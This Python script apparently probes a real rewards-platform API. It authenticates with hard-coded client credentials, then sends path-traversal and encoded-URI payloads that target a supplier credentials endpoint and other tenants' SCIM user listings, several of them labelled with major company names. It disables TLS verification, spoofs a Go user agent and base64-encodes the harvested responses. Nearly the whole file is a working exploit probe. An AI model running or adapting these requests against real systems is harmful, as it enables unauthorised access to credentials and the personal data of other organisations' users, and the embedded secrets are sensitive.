import json, time, base64, zlib, http.client, ssl, traceback

HOST = 'api.rewardgateway.net'
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
GO_UA = 'Go-http-client/1.1'
ACC = 'application/vnd.rewardgateway+json;version=3.0'
CID = 'e4d291779a69fc2844db37dd30f463ec'
CSEC = '200682950fbf2391c02301865b921d35'
OUT = {}
T0 = time.time()

# exact Go RequestURI (computed by Go stdlib url.Parse) for each injected externalId
ITEMS = [
    ('a_E2', '/x/../../v3/retailmeta/suppliers/1/credentials?i=9/scim/v2/Users?startIndex=1&count=100'),
    ('a_E3', '/x/../../v3/retailmeta/suppliers/1/credentials?k=9/scim/v2/Users?startIndex=1&count=100'),
    ('a_E4', '/x/../../v3/retailmeta/suppliers?i=9/scim/v2/Users?startIndex=1&count=100'),
    ('a_E5', '/..%2f..%2fv3%2fretailmeta%2fsuppliers%2f1%2fcred?/scim/v2/Users?startIndex=1&count=100'),
    ('a_E6', '/x//..//v3/retailmeta/suppliers/1/credentials?i=9/scim/v2/Users?startIndex=1&count=100'),
    ('a_E7', '/x/../../scim/v2/Groups?i=9/scim/v2/Users?startIndex=1&count=100'),
    ('a_E1', '/x/../../v3/retailmeta/suppliers/1/credentials?/scim/v2/Users?startIndex=1&count=100'),
    ('a_enc', '/%2e%2e%2fv3%2fretailmeta%2fsuppliers%2f1%2fcredentials%3f/scim/v2/Users?startIndex=1&count=100'),
    ('a_absq', '/v3/retailmeta/suppliers/1/credentials?/scim/v2/Users?startIndex=1&count=100'),
    ('a_hash', '/x/../../v3/retailmeta/suppliers/1/credentials'),
    ('a_dslash', '///v3/retailmeta/suppliers/1/credentials?/scim/v2/Users?startIndex=1&count=100'),
    ('a_base', '/i37089base/scim/v2/Users?startIndex=1&count=100'),
    ('x_comcast', '/8bc011d8-ee32-4270-a26f-b7fb417968f1/scim/v2/Users?startIndex=1&count=100'),
    ('x_bam', '/8bc011d2-0a4b-47a9-8c42-e5f7c91c720f/scim/v2/Users?startIndex=1&count=100'),
    ('x_causeway', '/8bc011dd-3b95-45c4-b29b-8931955d8577/scim/v2/Users?startIndex=1&count=100'),
    ('x_umusic', '/8bc011ce-20db-4680-a9a9-89ce6f7e8073/scim/v2/Users?startIndex=1&count=100'),
    ('x_itv', '/8bc011d9-1588-4b4d-939c-47c7ea3e32b1/scim/v2/Users?startIndex=1&count=100'),
    ('x_tesco', '/8bc011da-a152-4101-b743-9303e5430fb7/scim/v2/Users?startIndex=1&count=100'),
    ('x_fourfront', '/8bc011a0-05a3-4641-a4e4-222f957eb4b6/scim/v2/Users?startIndex=1&count=100'),
    ('x_inpex', '/9109dda1-469f-4b84-8b1d-2635bdbf5aa8/scim/v2/Users?startIndex=1&count=100'),
    ('x_esp', '/91c19309-60f5-46d8-8239-6ec51864426a/scim/v2/Users?startIndex=1&count=100'),
    ('x_ldk', '/935ebae7-0447-44fa-aa58-eec1745bd62e/scim/v2/Users?startIndex=1&count=100'),
]


def hreq(host, method, uri, headers=None, body=None, timeout=20):
    try:
        c = http.client.HTTPSConnection(host, 443, timeout=timeout, context=CTX)
        c.putrequest(method, uri, skip_host=True, skip_accept_encoding=True)
        h = {'Host': host, 'User-Agent': GO_UA}
        if headers:
            h.update(headers)
        for k, v in h.items():
            c.putheader(k, v)
        if body is not None:
            c.putheader('Content-Length', str(len(body)))
        c.endheaders()
        if body:
            c.send(body)
        r = c.getresponse()
        b = r.read(200000)
        hd = {}
        for k, v in r.getheaders():
            lk = k.lower()
            if lk in ('server', 'content-type', 'content-length', 'location'):
                hd[lk] = v
        c.close()
        return r.status, hd, b
    except Exception as e:
        return -1, {}, repr(e).encode()[:200]


def rec(s, hd, b, blen=120):
    return {'s': s, 'srv': hd.get('server', '')[:24], 'ct': hd.get('content-type', '')[:40],
            'loc': hd.get('location', '')[:80], 'n': len(b), 'b': b[:blen].decode('utf8', 'replace')}


def main():
    body = ('grant_type=partner&client_id=%s&client_secret=%s&partner_id=179'
            % (CID, CSEC)).encode()
    s, hd, b = hreq(HOST, 'POST', '/auth/access_token',
                    {'Content-Type': 'application/x-www-form-urlencoded', 'Accept': ACC}, body, timeout=25)
    tok = ''
    try:
        j = json.loads(b)
        tok = j.get('access_token', '')
    except Exception:
        pass
    OUT['auth'] = {'s': s, 'toklen': len(tok), 'b': b[:120].decode('utf8', 'replace')}
    AH = {'Authorization': 'Bearer ' + tok, 'Accept': ACC}

    OUT['r'] = []
    for nm, uri in ITEMS:
        s, hd, b = hreq(HOST, 'GET', uri, AH, timeout=20)
        r = rec(s, hd, b)
        r['n2'] = nm
        OUT['r'].append(r)

    # follow 302 once for a baseline SCIM path (maintenance hop)
    try:
        s2, hd2, b2 = hreq('maintenance.rewardgateway.com', 'GET', '/', {'Accept': ACC}, timeout=20)
        OUT['maint'] = rec(s2, hd2, b2, 80)
    except Exception as e:
        OUT['maint'] = {'e': repr(e)[:100]}

    # direct baselines from same egress (Go UA)
    for nm, uri in [('d_rm_cred', '/v3/retailmeta/suppliers/1/credentials'),
                    ('d_rm_sup', '/v3/retailmeta/suppliers'),
                    ('d_spc', '/scim/v2/ServiceProviderConfig')]:
        s, hd, b = hreq(HOST, 'GET', uri, AH, timeout=20)
        OUT[nm] = rec(s, hd, b)


try:
    main()
except Exception:
    OUT['exc'] = traceback.format_exc()[-800:]

OUT['el'] = round(time.time() - T0, 1)
raw = json.dumps(OUT, default=str, separators=(',', ':')).encode()
comp = base64.b64encode(zlib.compress(raw, 9)).decode()
print('OUTB64:' + comp)
print('END len', len(comp), 'raw', len(raw))